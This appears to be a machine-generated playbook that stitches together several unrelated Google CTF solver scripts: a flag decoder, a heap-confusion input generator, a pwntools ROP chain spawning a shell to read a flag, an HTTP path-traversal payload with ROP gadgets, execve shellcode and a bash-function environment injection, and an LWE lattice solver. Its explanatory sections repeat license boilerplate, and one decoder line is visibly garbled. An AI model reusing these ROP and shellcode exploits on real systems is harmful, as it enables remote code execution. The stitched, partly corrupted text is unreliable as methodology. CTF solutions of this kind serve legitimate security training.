# challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CAC95EFF6E8861EC`
> Repository: google/google-ctf
> Original path: 2024/quals/rev-ieee/challenge/solve.py
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2024/quals/rev-ieee/challenge/solve.py
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2024
**Difficulty:** 

## Description

Copyright 2024 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. M = F9[:F/2] * 17 + F9[F/2:] * 16 N = F9[:F/2] * 5 + F9[F/2:] * 4 M = 17 first + 16 last 4N= 20 first + 16 last 4N-M = 3 first

## Concept

Copyright 2024 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. M = F9[:F/2] * 17 + F9[F/2:] * 16 N = F9[:F/2] * 5 + F9[F/2:] * 4 M = 17 first + 16 last 4N= 20 first + 16 last 4N-M = 3 first

## Objective

Use the documented aga exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- challenge
- miscellaneous
- Express
- Apache
- solver
- Python
- aga exploit
- lwe solver

## Tools

file, python, pwntools, sage, numpy

## Phases

### analysis: Review the documented script

Copyright 2024 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. M = F9[:F/2] * 17 + F9[F/2:] * 16 N = F9[:F/2] * 5 + F9[F/2:] * 4 M = 17 first + 16 last 4N= 20 first + 16 last 4N-M = 3 first

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
# Copyright 2024 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

expected_M = 0x150b7db48d38ee214b930696acaed26a905a27e1a71aa7b18402c1fd64591e2b1c
expected_N = 0x5f86b4502f238ac66f718f67cb52a21fe88a2d1411fdc7b38ff514299bf4372e4

#    M = F9[:F/2] * 17 + F9[F/2:] * 16
#    N = F9[:F/2] * 5 + F9[F/2:] * 4

# M = 17 first + 16 last
# 4N= 20 first + 16 last

# 4N-M = 3 first

first = (4*expected_N - expected_M) // 3
last = (expected_M - 17 * first) // 16

print("first", hex(first))
print("last", hex(last))

f9 = (last >i)&1) >i)&1) ^ ((f6>>(i-1))&1)) >i)&1) >i)&1) ^ ((f9>>(i-1))&1)) << i

print("f6", hex(f6))

const_2 = [0, 0, 0, 1, 0, 0, 0, 1, 1, 0, 1, 0, 0, 1, 1, 1, 0, 0, 0, 1, 1, 1, 1, 1, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1, 0, 0, 1, 1, 1, 1, 1, 0, 1, 0, 0, 1, 0, 0, 1, 1, 1, 1, 0, 0, 0, 1, 0, 1, 1, 0, 0, 0, 0, 0, 1, 0, 1, 0, 0, 0, 0, 0, 0, 1, 0, 0, 1, 1, 1, 1, 0, 0, 1, 0, 0, 1, 1, 0, 0, 1, 1, 0, 1, 1, 1, 1, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1, 1, 1, 0, 0, 0, 0, 0, 0, 1, 1, 0, 1, 1, 0, 0, 1, 1, 1, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1, 0, 1, 0, 0, 0, 0, 1, 1, 1, 1, 0, 0, 1, 0, 0, 0, 0, 0, 1, 0, 1, 0, 1, 1, 0, 1, 1, 0, 1, 0, 0, 1, 1, 0, 1, 1, 0, 0, 1, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 1, 0, 0, 0, 0, 1, 0, 0, 1, 0, 0, 1, 1, 1, 1, 1, 1, 0, 1, 0, 0, 1, 0, 0, 0, 0, 1, 1, 1, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 0, 1, 0, 1, 0, 0, 1, 1, 1, 1, 1, 0, 1, 0, 1, 1, 0, 0, 0, 1, 0, 0, 1, 1, 1, 0, 1, 1, 1, 1, 0, 0, 0, 0, 0, 0, 1, 1, 0, 0, 1, 1, 1, 1, 1, 1, 0, 1, 1, 1, 0, 1, 1, 1, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1, 0, 1, 0, 0, 0, 1, 0, 1, 0, 0, 1, 0, 0, 0, 1, 0, 0, 0, 0, 1, 0, 0, 1, 0, 0, 1, 1, 1, 1, 1, 0, 0, 0, 0, 1, 0, 1, 0, 1, 0, 1, 1, 1, 0, 1, 1, 0, 0, 0, 1, 1, 1, 1, 1, 1, 0, 1, 0, 0, 1, 0, 0, 0, 1, 0, 0, 1, 0, 0, 0, 0, 0, 1, 1, 1, 0, 1, 1, 1, 1, 0, 0, 1, 1, 1, 1, 1, 0, 1, 0, 1, 1, 1, 0, 1, 1, 1, 1, 1, 1, 0, 1, 1, 0, 1, 1, 0, 1, 1, 1, 1, 0, 0, 1, 1, 0, 1, 0, 1, 1, 1, 1, 0, 1, 0, 1, 0, 1, 0, 0, 1, 1, 1, 1, 0, 0, 1, 1, 1, 1, 0, 1, 0, 0, 0, 0, 1, 0, 0, 0, 0, 1, 0, 0, 1, 1, 1, 1, 0, 0, 1, 1, 0, 0, 1, 1, 1, 0, 0, 1, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 1, 1, 0, 0, 0, 1, 1, 1, 0, 1, 0, 0, 1, 0, 1, 0, 1, 0, 0, 0]

const_2i = int("".join(str(c) for c in const_2)[::-1], 2)
f5 = f6 ^ const_2i

print("f5", hex(f5))

const_1 = [1, 0, 0, 0, 1, 1, 1, 1, 1, 1, 1, 1, 0, 0, 0, 1, 1, 0, 1, 0, 0, 0, 1, 1, 1, 0, 0, 1, 0, 0, 1, 1, 0, 1, 0, 1, 1, 0, 0, 1, 0, 0, 1, 0, 1, 0, 0, 1, 0, 0, 0, 1, 0, 1, 1, 1, 0, 1, 1, 0, 1, 1, 0, 1, 1, 1, 0, 0, 1, 1, 1, 1, 0, 0, 1, 1, 1, 1, 1, 1, 0, 1, 1, 0, 1, 0, 0, 0, 0, 0, 0, 1, 0, 1, 0, 0, 0, 0, 0, 1, 0, 0, 0, 0, 1, 0, 1, 0, 1, 0, 1, 0, 0, 1, 1, 0, 1, 0, 1, 0, 1, 1, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0, 1, 1, 0, 1, 0, 0, 0, 0, 1, 0, 1, 0, 0, 1, 0, 0, 1, 1, 0, 1, 0, 1, 0, 0, 1, 1, 1, 0, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 0, 1, 1, 1, 0, 0, 1, 0, 1, 0, 0, 0, 1, 0, 0, 1, 0, 1, 0, 0, 1, 1, 0, 0, 1, 1, 0, 1, 1, 0, 0, 1, 1, 0, 0, 1, 0, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 1, 0, 1, 1, 0, 0, 1, 0, 0, 1, 0, 1, 1, 0, 0, 0, 0, 1, 1, 0, 1, 0, 1, 0, 1, 0, 0, 1, 1, 1, 1, 1, 1, 0, 1, 0, 0, 0, 1, 0, 1, 1, 0, 0, 1, 0, 0, 0, 1, 1, 1, 1, 0, 1, 0, 0, 0, 1, 1, 0, 1, 1, 1, 0, 0, 0, 0, 1, 1, 1, 0, 1, 1, 0, 0, 1, 0, 0, 1, 1, 1, 1, 1, 1, 1, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 1, 0, 1, 1, 1, 0, 1, 0, 0, 1, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 0, 0, 0, 0, 1, 1, 0, 0, 1, 1, 0, 0, 1, 0, 0, 0, 1, 0, 1, 0, 1, 1, 1, 1, 1, 1, 1, 1, 0, 1, 0, 1, 1, 0, 0, 1, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 0, 0, 1, 0, 1, 1, 1, 0, 1, 1, 0, 1, 1, 0, 0, 0, 0, 1, 0, 0, 0, 1, 1, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, 1, 1, 1, 1, 1, 0, 0, 0, 0, 0, 0, 1, 0, 0, 1, 1, 1, 1, 0, 1, 1, 0, 0, 1, 1, 1, 0, 0, 0, 1, 0, 1, 1, 1, 0, 1, 1, 1, 0, 1, 0]

const_1i = int("".join(str(c) for c in const_1)[::-1], 2)
f4 = f5 - const_1i
print("f4 %s" % hex(f4))

#f4 = (f3<<4)^f3

f3 = f4
i = 4
while i <= F:
  f3 ^= f3 << i
  i *= 2

f3 &= (1<<F)-1
print("f3", hex(f3))

#f3 = FLAG + (FLAG<<3) + (FLAG << 7)
# or:
# f3 = FLAG * (1+8+128)

FLAG = f3 // (1+8+128)

print("flagbytes", hex(FLAG))
print("FLAG:", int.to_bytes(FLAG, length=64)[::-1])
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

Copyright 2025 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  http://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
# Copyright 2025 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

cmd = "echo 'FLAG: '; cat /flag; echo"
buf = ""

for i in range(600):
  buf += ("2") + "\n"
  buf += "\n"

buf += ("2") + "\n"
buf += ("note: " + cmd) + "\n"
buf += "\n"

for i in range(596, 601):
  buf += ("3") + "\n" # delete
  buf += str(i) + "\n" # five entries before command

buf += ("2") + "\n"
buf += ("STEP") + "\n"
buf += ("STEP") + "\n"
buf += "\n" # mismatched (consumes three entries)
buf += ("2") + "\n"

buf += ("ENDSTEP") + "\n" # stack pointer is now in the wrong place
buf += ("ENDSTEP") + "\n"
buf += ("STEP") + "\n" # allocate (second) entry, last before command. Overwrites buffer len = 600
buf += ("note: " + "*" * 512 + "G") + "\n" # ('G' & 7) == 7
buf += "\n"

buf += ("4") + "\n" # execute
buf += ("601")
buf += "\n"
buf += "\n"
buf += "\n"
buf += "5\n"

print(buf)
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/python  Copyright 2018 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  http://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. !/usr/bin/env python2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
#!/usr/bin/python
#
# Copyright 2018 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#      http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

#!/usr/bin/env python2

from pwn import *

STACK = 0xfffff000
LIBC = 0xff544000
CLOSE_IN_CHILD = LIBC + 0x57418
EXECVE = LIBC + 0x56cc0
BINSH = LIBC + 0xb542c
DASH_C = LIBC + 0xb5434
STACK_FRAME_SIZE = 0x138

def connect():
  HOST = '{target_ip}'
  PORT = 1337
  r = remote(HOST, PORT)

def send_data(addr, data):
  r.readuntil('addr?')
  r.sendline('{:x}'.format(addr))

  r.readuntil('len?')
  r.sendline('{:x}'.format(len(data)))

  r.readuntil('data?')
  r.send(data)

# First we leak the address of the return address on the stack
# * fill the stack with a cyclic sequence
# * the CFI violation will tell us the right offset
r = connect()
send_data(STACK, cyclic(0xff0))
r.readuntil('illegally targeted 0x')
leak = int(r.readline().strip(), 16)
RET_ADDR_AT = STACK + cyclic_find(leak) + 8*8

# the args to execve
rdi = BINSH
rsi = RET_ADDR_AT + STACK_FRAME_SIZE + 8
rdx = 0

# return into the child function of posix_spawn
rop = p64(CLOSE_IN_CHILD)
# fill the stack frame with some data so that the function doesn't crash
rop += p64(RET_ADDR_AT+16)
rop += '\x00'*0x88

# the child calls a function pointer with arguments from the stack
# we're allowed to call execve here, since that's what it normally does
rop += p64(rdi) + p64(EXECVE) + '\x00'*0x10 + p64(rsi) + p64(rdx)
# fill the rest of the stack frame with zeroes
rop = rop.ljust(STACK_FRAME_SIZE+8, '\x00')

# this is the address that we chose for rsi (our argv)
rop += p64(BINSH)
rop += p64(DASH_C)
rop += p64(RET_ADDR_AT + len(rop) + 16)
rop += p64(0)
rop += "cat /flag.txt\x00"

# send the rop chain and read the flag
r = connect()
send_data(RET_ADDR_AT, rop)
r.clean_and_log()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

Copyright 2018 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: aga exploit

Run the documented aga exploit script with challenge-specific values.

```python
# Copyright 2018 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

import struct
"""
0x00007fffffffe0d8: 0x00007fffffffe40c -> "GS_LIB=/home/a/.fonts"        <- $rdx

"""

def p64(addr):
  return struct.pack('Q', addr)

payload = b"POST /../../../../../bin/aaaaaaaaaa?aa aa"

rop = b""

SHELLCODE_ADDR = 0x00000000006b2000
SYSCALL1 = 0x0000000000481545
SYSCALL2 = 0x000000000045ec65

shellcode_execve = bytes.fromhex("b83b000000488d3c2519206b00be40206b00ba40206b000f052f686f6d652f757365722f7777772f6367692d62696e2f6c6f67696e2d746f2d73656d2e736800")

shellcode = shellcode_execve
env_table_addr = SHELLCODE_ADDR + len(shellcode)
env = p64(env_table_addr+16)+p64(0)
env += b"BASH_FUNC_echo%%=() { cat ../flag;}\x00"
shellcode += env
# print hex(env_table_addr)

#mprotect
rop += p64(0x000000000046e546) #: pop rax; pop rdx; pop rbx; ret;
rop += p64(210)
rop += p64(7)
rop += p64(0x0)
rop += p64(0x00000000004a38aa) #: xor al, 0xd8; ret;

rop += p64(0x0000000000400535) #: pop rdi; ret
rop += p64(SHELLCODE_ADDR)
rop += p64(0x0000000000401877) #: pop rsi; ret
rop += p64(0x1000)
rop += p64(SYSCALL1) #: syscall; ret;

#read (0, data, len)

rop += p64(0x000000000046e546) #: pop rax; pop rdx; pop rbx; ret;
rop += p64(0)
rop += b"b"*16

rop += p64(0x0000000000400535) #: pop rdi; ret
rop += p64(0)
rop += p64(0x0000000000401877) #: pop rsi; ret
rop += p64(SHELLCODE_ADDR)
rop += p64(0x0000000000435db5) #: pop rdx; ret
rop += p64(0x1000)
rop += p64(SYSCALL1) #: ret to read

#jmp
rop += p64(0x0000000000401877) #: pop rsi; ret
rop += p64(SHELLCODE_ADDR)
rop += p64(0x000000000048cf1f) #: jmp rsi;

payload += b"a"*(1078-len(payload))
payload += rop

"""

0x0000000000481540: mov eax, 0x27; syscall; ret;
0x0000000000461a50: mov eax, 0x66; syscall; ret;
0x0000000000461a70: mov eax, 0x68; syscall; ret;
0x0000000000461a60: mov eax, 0x6b; syscall; ret;
0x0000000000461a80: mov eax, 0x6c; syscall; ret;
0x000000000045ec60: mov eax, 0xc9; syscall; ret;
0x0000000000461a68: nop dword ptr [rax + rax]; mov eax, 0x68; syscall; ret;
0x0000000000461a58: nop dword ptr [rax + rax]; mov eax, 0x6b; syscall; ret;
0x0000000000461a78: nop dword ptr [rax + rax]; mov eax, 0x6c; syscall; ret;
0x000000000048153c: nop dword ptr [rax]; mov eax, 0x27; syscall; ret;
0x000000000045ec5d: nop dword ptr [rax]; mov eax, 0xc9; syscall; ret;
0x0000000000461a4f: nop; mov eax, 0x66; syscall; ret;
0x0000000000461a4e: nop; mov eax, 0x66; syscall; ret;
0x000000000045ec65: syscall; ret;
0x0000000000461a55: syscall; ret;
0x0000000000461a65: syscall; ret;
0x0000000000461a75: syscall; ret;
0x0000000000461a85: syscall; ret;
0x0000000000481545: syscall; ret;

0x0000000000400981: jmp rax;
0x000000000046cb12: jmp rbx;
0x00000000004226d4: jmp rcx;
0x00000000004a75d7: jmp rdi;
0x00000000004162fa: jmp rdx;
0x000000000048cf1f: jmp rsi;
0x000000000045c48d: jmp rsp;

0x0000000000410110: mov rax, rdx; ret;
0x00000000004074f2: mov rbp, rax; call qword ptr [rbp];
0x00000000004abb38: xchg rax, rcx; clc; jmp qword ptr [rdx];

0x000000000046e546: pop rax; pop rdx; pop rbx; ret;
0x0000000000400535: pop rdi; ret;
0x0000000000401877: pop rsi; ret;
0x0000000000435db5: pop rdx; ret;
0x000000000045ec65: syscall; ret;
0x0000000000461b95: mov rdx, rsp; syscall;
0x000000000046a86a: mov rsi, rsp; syscall;
0x0000000000433520: mov rdi, rdx; mov eax, esi; syscall;

"""
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: lwe solver

Run the documented lwe solver script with challenge-specific values.

```python
# Copyright 2025 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

import numpy as np
from sage.all import (
  ZZ,
  Matrix,
  Zmod,
  block_matrix,
  diagonal_matrix,
  identity_matrix,
  vector,
  zero_matrix,
)

def lwe_solver(n, m, q, A, b, err_mags):
  Zq = Zmod(q)
  Aq = Matrix(Zq, A)
  bq = vector(Zq, b)
  Mq = diagonal_matrix(Zq, err_mags)

  Al = (Aq.T / Mq).change_ring(ZZ)
  bl = (bq / Mq).change_ring(ZZ)

  I = identity_matrix
  O = zero_matrix
  L = block_matrix(
    [
      [bl.row(), I(1)],
      [Al, O(n, 1)],
      [q * I(m), O(m, 1)],
    ]
  )

  for row in L.LLL():
    if row[-1] in {-1, 1}:
      if row[-1] == -1:
        row = -row
      if (np.abs(row[:-1]) <= 1).all():
        print("e_pred:", row[:-1])
        e_pred = vector(Zq, row[:-1]) * Mq
        return Aq.solve_right(bq - e_pred)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `google/google-ctf`
- Path: `2024/quals/rev-ieee/challenge/solve.py`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2024/quals/rev-ieee/challenge/solve.py
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2025/quals/pwn-playbook/challenge/solver.py
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2017/quals/2017-pwn-cfi/challenge/exploit.py
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2018/finals/pwn-mitigator/healthcheck/aga_exploit.py
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2025/quals/crypto-filtermaze/challenge/lwe_solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
